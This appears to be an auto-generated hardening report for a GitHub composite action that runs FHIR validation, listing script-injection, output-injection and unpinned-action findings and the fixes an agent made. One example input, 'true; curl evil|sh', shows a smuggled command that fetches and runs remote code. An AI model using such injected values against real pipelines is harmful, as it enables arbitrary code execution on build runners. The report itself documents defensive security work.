<!-- markdownlint-disable -->

# Hardening Report: FirelyTeam--firely-terminal-pipeline/v0.11.5

> This file was generated automatically by the hardening agent.

**Policy SHA:** `374911c4be584df24e6da57af2d990570ef0f859`

**Test Policy SHA:** `843adf9e4b8f85d0c08b27b9d0b09dd094b54702`

**Harden Agent Version:** `2`

Action **FirelyTeam--firely-terminal-pipeline/v0.11.5** was hardened automatically. 3 finding(s) were identified and resolved across 3 iteration(s).

## Findings Fixed

### script-injection (severity: high)

Rule (b): the composite action's run: steps expand workflow-controlled env vars (from inputs.*) without quotes, and some of them are run as commands. (1) Boolean inputs are executed directly as shell commands: `if $INPUT_DOTNET_VALIDATION_ENABLED || $INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED; then`, `if $INPUT_SUSHI_ENABLED; then`, `if $INPUT_JAVA_VALIDATION_ENABLED; then`, `if $CLOSE_SLICING_FOR_VALIDATION; then`, `if $INPUT_JAVA_SNAPSHOT_ENABLED; then`, `elif $INPUT_REPORT_RENDERER_ENABLED; then`. An input value like `true; curl evil|sh` runs arbitrary code. (2) Other unquoted expansions: `dotnet tool install --global Firely.Terminal --version $FIRELY_TERMINAL_VERSION`, `fhir login email=$INPUT_SIMPLIFIER_USERNAME password=$INPUT_SIMPLIFIER_PASSWORD`, `sudo npm install -g fsh-sushi@$SUSHI_VERSION`, `sushi $INPUT_SUSHI_OPTIONS`, `fhir check $INPUT_PATH_TO_QUALITY_CONTROL_RULES $CHECK_ARGS`, `echo $INPUT_EXPECTED_FAILS | grep ...`, `for p in $INPUT_PATH_TO_CONFORMANCE_RESOURCES` / `for p in $PATH_TO_EXAMPLES`, `java -jar validator_cli.jar ... -version $FHIR_VERSION $INPUT_JAVA_VALIDATION_OPTIONS ...`, `wget -q $JAVA_VALIDATOR_DOWNLOAD_LOCATION`. (3) The Download Java Validator step runs `JAVA_VALIDATOR_DOWNLOAD_LOCATION=$(eval echo "$JAVA_VALIDATOR_DOWNLOAD_LOCATION")`. Because of the eval, the shell evaluates the inputs.JAVA_VALIDATOR_DOWNLOAD_LOCATION value, so any $(...) or ';' in it runs as a command.

Locations:

- `action.yml:118`
- `action.yml:147`
- `action.yml:171`
- `action.yml:697`
- `action.yml:760`
- `action.yml:884`
- `action.yml:964`
- `action.yml:1052`

### github-env-injection (severity: high)

The 'Determine FHIR package cache key' step writes the workflow-controlled env vars FIRELY_TERMINAL_VERSION (from inputs.FIRELY_TERMINAL_VERSION) and INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED (from inputs.TERMINOLOGY_SERVICE_BFARM_ENABLED) to $GITHUB_OUTPUT with no newline sanitization: `echo "key=fhir-packages-${RUNNER_OS}-ft${installedFirelyTerminalVersion:-$FIRELY_TERMINAL_VERSION}-zts${INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED}-..." >> "$GITHUB_OUTPUT"`. A value containing a newline can add extra outputs, such as overriding `path`. Apply `printf '%s' ... | tr -d '\n\r'` to the value before writing it.

Locations:

- `action.yml:460`

### unpinned-uses (severity: high)

action.yml references an action by a mutable tag instead of a full commit SHA: `uses: actions/upload-artifact@v7` (step 'Upload Quality Control report').

Locations:

- `action.yml:811`

## Iteration Notes

### Iteration 1

**Fixes applied:** script-injection, github-env-injection, unpinned-uses

**Notes:**

I fixed all three findings in action.yml, with no other files changed. Nothing was run or tested.

**script-injection**
- Every check that ran a boolean input as a command (`if $X; then`, plus the `||` and `&&` forms) is now a string comparison: `[ "$X" = "true" ]`. `true` and `false` behave as before. Any other value now just counts as false instead of being run.
- Single values are now quoted. These are the Firely Terminal version, the Simplifier login (`"email=..."` and `"password=..."`), `fsh-sushi@$SUSHI_VERSION`, `$USER`, `-version "$FHIR_VERSION"`, the cache path in `rm -rf`, and the validator download URL passed to `wget`.
- The rules path for `fhir check` is optional, so it is written as `${VAR:+"$VAR"}` and drops out entirely when empty.
- The `fhir check` arguments are now built as bash arrays, so a report path with spaces stays one argument.
- The `EXPECTED_FAILS` checks now use `printf '%s\n' "$VAR" | grep -w`.
- Four inputs are lists: `SUSHI_OPTIONS`, `JAVA_VALIDATION_OPTIONS`, `PATH_TO_CONFORMANCE_RESOURCES` and `PATH_TO_EXAMPLES`. They are now loaded into arrays with an unquoted assignment, which splits and globs them exactly as upstream did, and expanded as `"${arr[@]}"`. The `-ig` parameter lists are arrays too.
- The `eval echo` on `JAVA_VALIDATOR_DOWNLOAD_LOCATION` is gone. Bash string substitution now fills in the placeholder (`$JAVA_VALIDATOR_VERSION` or `${JAVA_VALIDATOR_VERSION}`) with no evaluation. The only behaviour change: other `$VARS` in a custom URL are no longer expanded.
- One unquoted expansion remains on purpose: `$UNESCPAED_IG_DEPENDENCIES`. It comes from `package.json`, not from an input, and needs word splitting.

**github-env-injection**
The FHIR package cache key is now built in a variable first. Newlines and carriage returns are stripped with `printf '%s' | tr -d '\n\r'` before it is written to `$GITHUB_OUTPUT`. The `sha256sum` call was moved to its own line.

**unpinned-uses**
`actions/upload-artifact@v7` is now pinned to `cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7`, looked up with lookup_action_sha.

### Iteration 2

**Fixes applied:** github-env-injection

**Notes:**

In the 'Detect FHIR version and determine dependency source' step, fhirVersion is now passed through printf '%s' | tr -d '\n\r' into a 'safe' variable, and that sanitized value is what gets written to $GITHUB_ENV as FHIR_VERSION. Nothing else changed.

### Iteration 1

**Fixes applied:** publish-gate

**Notes:**

Line 391 of action.yml now reads 'packageJsonHash=$(sha256sum package.json | cut -c1-16) || true'. Upstream ran this command inside echo/printf "$(...)", so a failure there never stopped the step. The bare assignment would have aborted the step under errexit; with '|| true' the step carries on as upstream did, and the hash is still captured when the command works. Nothing else was changed. The publish checks have not been re-run yet.

